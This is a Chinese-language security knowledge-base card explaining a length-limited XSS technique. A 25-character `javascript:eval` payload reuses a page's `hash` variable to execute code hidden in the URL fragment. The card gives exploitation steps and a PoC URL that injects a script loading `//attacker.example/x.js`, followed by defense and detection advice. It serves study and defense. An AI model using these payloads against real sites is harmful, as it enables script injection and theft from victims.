---
id: web-generic-xss-length-limit-page-variable-hash-eval
title: 长度受限 XSS 复用页面 hash 变量：javascript:eval 模板串拼单引号 + %2b 编码加号，25 字符执行 location.hash 载荷
type: scenario
domain: web
path: web/generic/xss
technique: length-limit-existing-page-variable-hash-eval
tags:
- xss
- length-limit
- javascript-uri
- location-hash
- eval
- template-literal
- url-decoding
- payload-construction
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T19:09:51+08:00'
  notes: 已对照原文与截图核对：页面已有 const hash=document.location.hash 时，javascript:eval(`'`+hash) 恰 25 字符（原文 .length==25），加号在 ?xss= 查询串中需写 %2b/%252b，模板字符串拼出单引号与 hash 相加成 '#...' 交给 eval，# 后藏完整 JS 载荷；原文 POC 的 %252b 写法与 img/05 截图中的 eval(`%27`%252blocation.hash) 变体均已在卡内注明。dedup 复跑除自身外均为 related（最高为既有 location-hash-tail-eval 卡 cos 0.9288，其注入代码直接读 location.hash，与本卡复用页面 hash 变量不同），不合并。无来源 URL/文章 ID/比赛名泄漏。未实机验证。
url: /docs/web/generic/xss/web-generic-xss-length-limit-page-variable-hash-eval/
draft: false
kb_aliases:
- javascript:eval(`'`+hash)
- 复用页面变量 location.hash
- eval 加号拼接 hash
- '%2b 百分号编码加号'
- 模板字符串拼单引号
- hash 尾部藏 payload
---

## 一句话结论

当页面自身已把 `document.location.hash` 存进名为 `hash` 的变量（如 hash 路由/Ajax 导航应用）时，长度受限的 `<a href="javascript:...">` 注入只需 25 字符的 `` javascript:eval(`'`+hash) ``（查询串里 `+` 写成 `%2b` / `%252b`）：javascript: URL 执行前先做一次 URL 百分号解码，模板字符串 `` `'` `` 得到单引号，与 hash 字符串相加成 `'#';...` 交给 `eval`，`'#'` 先被解析为字符串字面量，随后 `;` 之后的代码即为任意 JS——真正的代码藏在 `#` 之后（不发送到服务器、常不被过滤）。

## 原理

- **注入上下文**：`<a href="javascript:...">` 点击后执行后面的 JS，执行上下文为页面自身源。
- **复用页面既有变量省字符**：页面脚本 `const hash = document.location.hash;` 把整个片段（含开头 `#`）存进变量 `hash`。长度受限时不必写 `location.hash`（13 字符），只写 `hash`（4 字符）。
- **模板字符串 + 拼接构造 eval 源码**：`` eval(`'`+hash) `` 中 `` `'` `` 是一个值为单引号字符 `'` 的模板字符串；与 `hash` 相加得到字符串 `'#';...`。eval 解析时先把 `'#'` 当作字符串字面量（`#` 落在引号内），随后 `;` 之后的 `d=document;...` 就是可执行的攻击者代码。若 hash 里的载荷以 `';` 开头：`'' + "#" + "';d=..."` → `'#';d=document;...`，刚好闭合。
- **`+` 为什么必须百分号编码**：URL 查询串里的 `+` 会被服务端解码成空格（变成 `` `'` hash `` 语法错误）。写作 `%2b` 经 javascript: URL 的百分号解码还原成 `+`；若参数还要经过服务端一次 URL 解码（如 `?xss=` 反射），源码中要写 `%252b`，服务端解一次得 `%2b`，浏览器 URL 解析再解一次得 `+`。原文截图版还写成 `` eval(`%27`%252blocation.hash) ``（`%27` 同理解码为 `'`，并直接引用 `location.hash`）。
- **为什么长度够用**：`` javascript:eval(`'`+hash) `` 恰 25 字符（含 `javascript:` 前缀与 `+` 的 `%2b` 占位 3 字符则约 27），满足 32 字符预算；完整利用代码（如动态插 `<script src=//attacker.example/x.js>`）放在 `#` 之后，不计入长度也不发往服务器。
- **边界**：页面必须已把 hash 存进名为 `hash` 的变量且该作用域对 javascript: URI 可见；未过滤 `javascript:`；需一次点击；若 CSP 禁止 `unsafe-eval` 则 eval 被拦。

## 触发条件

- 注入点在 `<a href="javascript:...">` 且长度受限（约 25-32 字符以内）。
- 目标页 JS 已把 `document.location.hash` 存进 `hash` 变量（如 Ajax/hash 导航页面），供 javascript: URI 求值时读取。
- `javascript:` 未被过滤；页面 CSP 允许 eval；需受害者点击链接。

## 利用步骤

1. 阅读页面 JS，确认存在 `const hash = document.location.hash;` 之类变量（变量名越短越好，本例为 `hash`）。
2. 构造注入 payload：`` javascript:eval(`'`+hash) ``（25 字符）；按参数解码层数把 `+` 写成 `%2b` 或 `%252b`。
3. 在 URL 的 `#` 后追加：`#';d=document;s=d.createElement('script');s.src='//attacker.example/x.js';d.body.appendChild(s)`（以 `';` 先闭合 eval 内字符串字面量）。
4. 诱导受害者点击 Click 链接：`eval('#' + ";d=document;...")` 执行，动态插入外部脚本加载攻击者 JS。

## PoC

```html
<!-- 页面已存在: <script>const hash = document.location.hash;</script> -->
<a href="javascript:eval(`'`%252bhash)">Click</a>
```

```text
# 原文演示的完整反射 URL（hash 段在 # 之后，不发送给服务器）
https://victim.example/?xss=<script>const hash=document.location.hash;</script><a href="javascript:eval(`'`%252bhash)">Click</a>#';d=document;s=d.createElement('script');s.src='//attacker.example/x.js';d.body.appendChild(s)
```

```text
# 字符数
javascript:eval(`'`+hash)  -> 25
（原文截图变体 eval(`%27`%252blocation.hash)：在服务端解一次 %252b→%2b 后进入属性，
 浏览器 javascript: URL 再百分号解码 %2b→+、%27→'，最终执行 eval(`'`+location.hash)）
```

## 变体与关联

- 同样把 payload 放进 `location.hash` 尾部、但由注入代码直接读 `location.hash`（如 `eval(location.hash.slice(1))`）的多执行器写法见 [[web-generic-xss-location-hash-tail-eval-executor-payload]]；本卡特征是复用页面已存好的短变量 `hash`，并用模板字符串 `` `'` `` + `+` 拼接经 URL 解码成 eval 源码。
- hash 进 innerHTML/document.write/eval 三类 sink 的基础对照见 [[web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks]]。
- javascript: URL 百分号解码嵌引号的通用行为见 [[web-generic-xss-javascript-uri-percent-decode-quote-firefox-nav-halt]]；eval 黑名单 + 长度限制下 `eval(location.hash.slice(1))` 变体见 [[web-generic-xss-eval-blacklist-length-filter-bypass]]。
- 不用页面变量时的最短载体是 `eval(name)` + window.name，见 [[web-generic-xss-length-limit-href-js-uri-eval-name]]。

## 检测与防御

- **协议白名单**：href 等 URL 属性拒绝 `javascript:`，输出做属性上下文编码；不把长度限制当安全边界。
- **不把 location.hash 原样送进 eval**：hash 内容是用户可控输入，应结构化解析/白名单校验，绝不 `eval` 拼接。
- **CSP**：禁止 `unsafe-eval` 可直接拦住 `eval(...)` 执行路径。
- **检测**：请求参数中出现 `javascript:eval(`、`` `'`%2 ``、`%252b` 等短特征；`javascript:` 后跟 `hash` 变量名的短反射；前端对 `eval(` 与 hash 组合做静态检查。

